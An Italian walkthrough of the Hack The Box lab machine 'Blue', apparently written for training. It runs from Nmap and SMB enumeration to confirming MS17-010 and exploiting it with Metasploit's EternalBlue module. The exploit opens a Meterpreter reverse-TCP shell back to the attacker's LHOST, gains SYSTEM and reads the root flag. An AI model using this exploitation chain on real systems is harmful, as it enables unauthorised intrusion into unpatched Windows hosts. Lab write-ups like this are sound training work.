# HTB Blue — Write-up

## 1. Recon — Scansione iniziale

Per prima cosa eseguo una scansione Nmap per identificare porte, servizi, versioni e informazioni sul sistema operativo:

```bash
nmap -sC -sV 10.129.72.157
```

Il risultato principale è:

```text
PORT      STATE SERVICE      VERSION
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Windows 7 Professional 7601 Service Pack 1
49152/tcp open  msrpc        Microsoft Windows RPC
49153/tcp open  msrpc        Microsoft Windows RPC
49154/tcp open  msrpc        Microsoft Windows RPC
49155/tcp open  msrpc        Microsoft Windows RPC
49156/tcp open  msrpc        Microsoft Windows RPC
49157/tcp open  msrpc        Microsoft Windows RPC
```

Nmap identifica inoltre:

```text
Service Info: Host: HARIS-PC; OS: Windows
```

e tramite `smb-os-discovery`:

```text
OS: Windows 7 Professional 7601 Service Pack 1
Computer name: haris-PC
NetBIOS computer name: HARIS-PC
Workgroup: WORKGROUP
```

### Osservazioni

Le porte più interessanti sono:

- **135** → Microsoft RPC
    
- **139** → NetBIOS/SMB
    
- **445** → SMB
    

In particolare, le porte **139 e 445** indicano la presenza di SMB, quindi decido di concentrare l'enumerazione su questo servizio.

---

## 2. Enumerazione SMB

Utilizzo `enum4linux-ng` per ottenere ulteriori informazioni sul servizio SMB:

```bash
enum4linux-ng -A 10.129.72.157
```

### Informazioni ottenute

Il tool conferma che SMB è accessibile:

```text
SMB is accessible on 445/tcp
SMB over NetBIOS is accessible on 139/tcp
```

Viene inoltre rilevato il supporto ai seguenti dialetti:

```text
SMB 1.0: true
SMB 2.0.2: true
SMB 2.1: true
SMB 3.0: false
SMB 3.1.1: false
```

Un'informazione particolarmente interessante è:

```text
SMB signing required: false
```

Viene nuovamente identificato il sistema operativo:

```text
OS: Windows 7 Professional 7601 Service Pack 1
OS version: 6.1
OS build: 7601
```

Il server permette inoltre una sessione SMB anonima/null session:

```text
Server allows authentication via username '' and password ''
```

Tuttavia l'enumerazione di utenti e gruppi tramite RPC restituisce:

```text
STATUS_ACCESS_DENIED
```

Quindi l'accesso anonimo è presente, ma non permette una enumerazione completa.

### Ragionamento

A questo punto abbiamo diverse informazioni interessanti:

```text
Windows 7 SP1
+
SMB su 139/445
+
SMBv1 supportato
+
SMB signing non obbligatorio
```

Non conoscendo ancora quale vulnerabilità sia presente, invece di presumere una CVE specifica, utilizzo gli script NSE di Nmap dedicati alla ricerca delle vulnerabilità.

---

## 3. Ricerca delle vulnerabilità

Eseguo:

```bash
nmap -p139,445 --script vuln 10.129.72.157
```

Il risultato più importante è:

```text
smb-vuln-ms17-010:

VULNERABLE:
Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)

State: VULNERABLE

CVE:CVE-2017-0143

Risk factor: HIGH
```

Quindi abbiamo una conferma concreta che il sistema è vulnerabile a **MS17-010**, una vulnerabilità di Remote Code Execution presente nell'implementazione SMBv1 di Windows.

A questo punto non stiamo più facendo un'ipotesi: la vulnerabilità è stata verificata da Nmap.

---

## 4. Exploitation con Metasploit

Avvio Metasploit:

```bash
msfconsole
```

Cerco un modulo relativo alla vulnerabilità:

```text
search ms17-010
```

Seleziono il modulo appropriato:

```text
use 0
```

Il modulo utilizzato è:

```text
exploit/windows/smb/ms17_010_eternalblue
```

Controllo le opzioni:

```text
show options
```

Imposto l'indirizzo della macchina target:

```text
set RHOSTS 10.129.72.157
```

Il payload utilizzato è:

```text
windows/x64/meterpreter/reverse_tcp
```

Imposto quindi il mio indirizzo di ascolto:

```text
set LHOST <IP della macchina attaccante>
```

Dopo aver configurato le opzioni necessarie, eseguo l'exploit:

```text
run
```

L'exploit ha successo e viene aperta una sessione Meterpreter.

---

## 5. Verifica dei privilegi

Una volta ottenuta la sessione, verifico con quale account sto operando:

```text
getuid
```

Il risultato è:

```text
Server username: NT AUTHORITY\SYSTEM
```

Questo è un risultato molto importante.

La sessione non è stata ottenuta come semplice utente, ma direttamente con i privilegi di:

```text
NT AUTHORITY\SYSTEM
```

Non è quindi necessario effettuare una privilege escalation successiva.

---

## 6. Enumerazione degli utenti locali

Per verificare quali account locali esistono sulla macchina apro una shell Windows:

```text
shell
```

e utilizzo:

```cmd
net user
```

Il sistema restituisce:

```text
Admin
Guest
haris
```

Sono quindi presenti **3 account locali**.

È importante distinguere questa informazione da `getuid`:

```text
getuid
```

indica **con quale account sto eseguendo la sessione**, mentre:

```cmd
net user
```

indica **quali account locali esistono sulla macchina**.

---

## 7. Ricerca delle flag

Essendo `NT AUTHORITY\SYSTEM`, posso accedere direttamente ai file presenti nei profili degli utenti senza dover aprire il loro desktop grafico.

Per prima cosa posso visualizzare i profili:

```cmd
dir C:\Users
```

Cerco quindi il Desktop dell'Administrator:

```cmd
dir C:\Users\Administrator\Desktop
```

Viene trovato:

```text
root.txt
```

La root flag può essere letta con:

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

La presenza della flag nel Desktop dell'Administrator conferma inoltre che i privilegi SYSTEM ottenuti tramite l'exploit permettono di accedere ai file del suo profilo.

---

# Risultati principali

|Informazione|Risultato|
|---|---|
|IP|`10.129.72.157`|
|Hostname|`HARIS-PC`|
|OS|Windows 7 Professional SP1|
|SMB|139/445|
|SMBv1|Supportato|
|Vulnerabilità|MS17-010|
|CVE|CVE-2017-0143|
|Exploit|EternalBlue|
|Sessione|Meterpreter|
|Privilegi|`NT AUTHORITY\SYSTEM`|
|Utenti locali|Admin, Guest, haris|
|Root flag|`C:\Users\Administrator\Desktop\root.txt`|

# Lezione principale

La parte più importante di questa macchina non è semplicemente conoscere EternalBlue.

Il percorso seguito è stato:

```text
Nmap
 ↓
Identificazione di SMB
 ↓
Enumerazione SMB
 ↓
Identificazione di Windows 7 + SMBv1
 ↓
Ricerca delle vulnerabilità
 ↓
MS17-010 confermata
 ↓
Ricerca del modulo Metasploit
 ↓
Exploitation
 ↓
Verifica con getuid
 ↓
NT AUTHORITY\SYSTEM
```

Il punto fondamentale è **non dover conoscere in anticipo la vulnerabilità**.

In una macchina sconosciuta, il ragionamento deve partire dalle informazioni raccolte e procedere progressivamente verso un'ipotesi verificabile:

**informazione → enumerazione → ipotesi → verifica → exploit.**
